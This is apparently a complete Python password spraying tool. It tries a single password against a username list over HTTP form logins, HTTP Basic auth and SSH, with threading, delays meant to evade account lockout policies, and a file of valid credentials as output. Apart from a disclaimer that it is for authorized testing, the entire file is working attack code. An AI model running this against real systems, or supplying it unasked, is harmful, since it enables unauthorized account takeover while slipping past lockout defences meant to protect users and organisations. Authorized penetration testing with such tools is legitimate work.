#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════╗
║      PASSWORD SPRAY TOOL — Xerxes Bytes (XBS)            ║
║   "We will find a way, or we will make a way."           ║
╚══════════════════════════════════════════════════════════╝

Tests a SINGLE password against a LIST of usernames across
multiple protocols — the opposite of brute force.
Designed to avoid account lockout policies.

Supported protocols: HTTP Form, HTTP Basic, SSH
Built for authorized penetration testing only.

Author  : Xerxes Bytes (XBS)
GitHub  : https://github.com/ZopIros
"""

import argparse
import sys
import threading
import time
import urllib.request
import urllib.error
import urllib.parse
import base64
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime

# ─── ANSI Colors ────────────────────────────────────────────────────────────
R  = "\033[91m"
G  = "\033[92m"
Y  = "\033[93m"
B  = "\033[94m"
M  = "\033[95m"
C  = "\033[96m"
W  = "\033[97m"
DIM = "\033[2m"
RST = "\033[0m"
BOLD = "\033[1m"

BANNER = f"""
{Y}{BOLD}╔══════════════════════════════════════════════════════════╗
║     PASSWORD SPRAY TOOL  ⚔️   Xerxes Bytes (XBS)         ║
║   "We will find a way, or we will make a way."           ║
╚══════════════════════════════════════════════════════════╝{RST}
{DIM}  For authorized penetration testing only.{RST}
"""

# ─── Protocol Handlers ───────────────────────────────────────────────────────

def spray_http_basic(url: str, username: str, password: str,
                     timeout: int, extra_headers: dict) -> tuple[bool, int]:
    creds = base64.b64encode(f"{username}:{password}".encode()).decode()
    req   = urllib.request.Request(url)
    req.add_header("Authorization", f"Basic {creds}")
    req.add_header("User-Agent", "Mozilla/5.0 (XBS-PasswordSpray/1.0)")
    for k, v in extra_headers.items():
        req.add_header(k, v)
    try:
        resp = urllib.request.urlopen(req, timeout=timeout)
        return resp.status == 200, resp.status
    except urllib.error.HTTPError as e:
        return False, e.code
    except Exception:
        return False, 0


def spray_http_form(url: str, username: str, password: str,
                    user_field: str, pass_field: str,
                    success_str: str, fail_str: str,
                    timeout: int, extra_headers: dict) -> tuple[bool, int]:
    data = urllib.parse.urlencode({user_field: username, pass_field: password}).encode()
    req  = urllib.request.Request(url, data=data, method="POST")
    req.add_header("Content-Type", "application/x-www-form-urlencoded")
    req.add_header("User-Agent", "Mozilla/5.0 (XBS-PasswordSpray/1.0)")
    for k, v in extra_headers.items():
        req.add_header(k, v)
    try:
        resp    = urllib.request.urlopen(req, timeout=timeout)
        body    = resp.read(4096).decode("utf-8", errors="ignore")
        status  = resp.status
        fin_url = resp.geturl()
        if success_str and success_str.lower() in body.lower():
            return True, status
        if fail_str and fail_str.lower() in body.lower():
            return False, status
        if status == 200 and "login" not in fin_url.lower():
            return True, status
        return False, status
    except urllib.error.HTTPError as e:
        return False, e.code
    except Exception:
        return False, 0


def spray_ssh(host: str, port: int, username: str, password: str, timeout: int) -> tuple[bool, str]:
    try:
        import paramiko
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        client.connect(host, port=port, username=username, password=password,
                       timeout=timeout, allow_agent=False, look_for_keys=False)
        client.close()
        return True, "Authentication successful"
    except ImportError:
        return False, "paramiko not installed (pip install paramiko)"
    except Exception as e:
        msg = str(e)
        if "Authentication failed" in msg:
            return False, "Auth failed"
        if "timed out" in msg.lower():
            return False, "Timeout"
        return False, msg[:40]


# ─── Spray Engine ─────────────────────────────────────────────────────────────

class PasswordSpray:
    def __init__(self, args):
        self.protocol   = args.protocol
        self.target     = args.target
        self.port       = args.port
        self.password   = args.password
        self.users      = self._load_users(args.users)
        self.threads    = args.threads
        self.delay      = args.delay
        self.timeout    = args.timeout
        self.user_field = args.user_field
        self.pass_field = args.pass_field
        self.success    = args.success
        self.fail       = args.fail
        self.output     = args.output
        self.verbose    = args.verbose
        self._lock      = threading.Lock()
        self.found      = []
        self.tried      = 0
        self._start     = 0.0

        # Parse extra headers
        self.extra_heads = {}
        if hasattr(args, "headers") and args.headers:
            for part in args.headers.split(";"):
                if ":" in part:
                    k, v = part.split(":", 1)
                    self.extra_heads[k.strip()] = v.strip()

    def _load_users(self, path: str) -> list[str]:
        try:
            with open(path, "r", encoding="utf-8", errors="ignore") as f:
                users = [l.strip() for l in f if l.strip() and not l.startswith("#")]
            return users
        except FileNotFoundError:
            print(f"{R}[!] User list not found: {path}{RST}")
            sys.exit(1)

    def _spray_one(self, username: str):
        if self.delay > 0:
            time.sleep(self.delay)

        if self.protocol == "http-basic":
            success, status = spray_http_basic(
                self.target, username, self.password,
                self.timeout, self.extra_heads
            )
            detail = f"HTTP {status}"
        elif self.protocol == "http-form":
            success, status = spray_http_form(
                self.target, username, self.password,
                self.user_field, self.pass_field,
                self.success, self.fail,
                self.timeout, self.extra_heads
            )
            detail = f"HTTP {status}"
        elif self.protocol == "ssh":
            host = self.target.replace("ssh://", "").split(":")[0]
            success, detail = spray_ssh(host, self.port, username, self.password, self.timeout)
        else:
            success, detail = False, "Unknown protocol"

        with self._lock:
            self.tried += 1
            elapsed = time.time() - self._start
            rate    = self.tried / elapsed if elapsed > 0 else 0
            if self.verbose:
                sym = G + "[✓]" + RST if success else DIM + "[-]" + RST
                print(
                    f"\r  {sym}  {username:<30}  {detail:<12}  "
                    f"{self.tried}/{len(self.users)}  {rate:.0f}/s   ",
                    end="", flush=True
                )
        if success:
            with self._lock:
                self.found.append((username, self.password, detail))
            print(f"\n{G}{BOLD}  [✓] VALID  {username}  :  {self.password}  ({detail}){RST}")

    def run(self):
        print(f"\n{Y}[*]{RST} Protocol : {BOLD}{self.protocol.upper()}{RST}")
        print(f"{Y}[*]{RST} Target   : {self.target}")
        print(f"{Y}[*]{RST} Password : {BOLD}{self.password}{RST}")
        print(f"{Y}[*]{RST} Users    : {len(self.users):,}")
        print(f"{Y}[*]{RST} Threads  : {self.threads}")
        print(f"{Y}[*]{RST} Delay    : {self.delay}s  {DIM}(lockout protection){RST}")
        print(f"\n{B}[~]{RST} Spraying...\n")

        self._start = time.time()
        with ThreadPoolExecutor(max_workers=self.threads) as ex:
            futures = [ex.submit(self._spray_one, u) for u in self.users]
            for f in as_completed(futures):
                pass

        elapsed = time.time() - self._start
        print()

        print(f"\n{C}{'═'*56}{RST}")
        if self.found:
            print(f"{G}{BOLD}  [+] SUCCESSFUL LOGINS ({len(self.found)}):{RST}")
            for u, p, d in self.found:
                print(f"      {G}{u}  :  {p}  ({d}){RST}")
        else:
            print(f"{R}  [-] No successful logins with password: {self.password}{RST}")
        print(f"{DIM}  Sprayed {self.tried:,} users in {elapsed:.2f}s.{RST}")
        print(f"{C}{'═'*56}{RST}")

        if self.output and self.found:
            ts   = datetime.now().strftime("%Y%m%d_%H%M%S")
            path = self.output if "." in self.output else f"{self.output}_{ts}.txt"
            with open(path, "w") as f:
                f.write(f"# Password Spray Results — Xerxes Bytes\n")
                f.write(f"# Target  : {self.target}\n")
                f.write(f"# Password: {self.password}\n\n")
                for u, p, d in self.found:
                    f.write(f"{u}:{p}  ({d})\n")
            print(f"{G}[+]{RST} Saved to {path}")


# ─── CLI ─────────────────────────────────────────────────────────────────────

def main():
    print(BANNER)
    parser = argparse.ArgumentParser(
        description="Password Spray Tool — Xerxes Bytes (XBS)"
    )
    parser.add_argument("-t",  "--target",     required=True, help="Target URL or SSH host")
    parser.add_argument("-p",  "--password",   required=True, help="Single password to spray")
    parser.add_argument("-U",  "--users",      required=True, help="Username list file")
    parser.add_argument("--protocol",          choices=["http-form", "http-basic", "ssh"],
                        default="http-form",   help="Protocol (default: http-form)")
    parser.add_argument("--port",              type=int, default=22, help="SSH port (default: 22)")
    parser.add_argument("-T",  "--threads",    type=int, default=3,  help="Thread count (default: 3)")
    parser.add_argument("--delay",             type=float, default=1.0,
                        help="Delay between requests in seconds (default: 1.0 — avoids lockouts)")
    parser.add_argument("--timeout",           type=int, default=8,   help="Timeout in seconds (default: 8)")
    parser.add_argument("--user-field",        default="username",    help="Form username field (default: username)")
    parser.add_argument("--pass-field",        default="password",    help="Form password field (default: password)")
    parser.add_argument("--success",           default="",            help="Success indicator string in response body")
    parser.add_argument("--fail",              default="",            help="Failure indicator string in response body")
    parser.add_argument("--headers",           default="",            help="Extra headers 'Key:Val; Key2:Val2'")
    parser.add_argument("-o",  "--output",     default=None,          help="Output file for valid results")
    parser.add_argument("-v",  "--verbose",    action="store_true",   help="Show each attempt live")
    args = parser.parse_args()

    spray = PasswordSpray(args)
    spray.run()


if __name__ == "__main__":
    main()
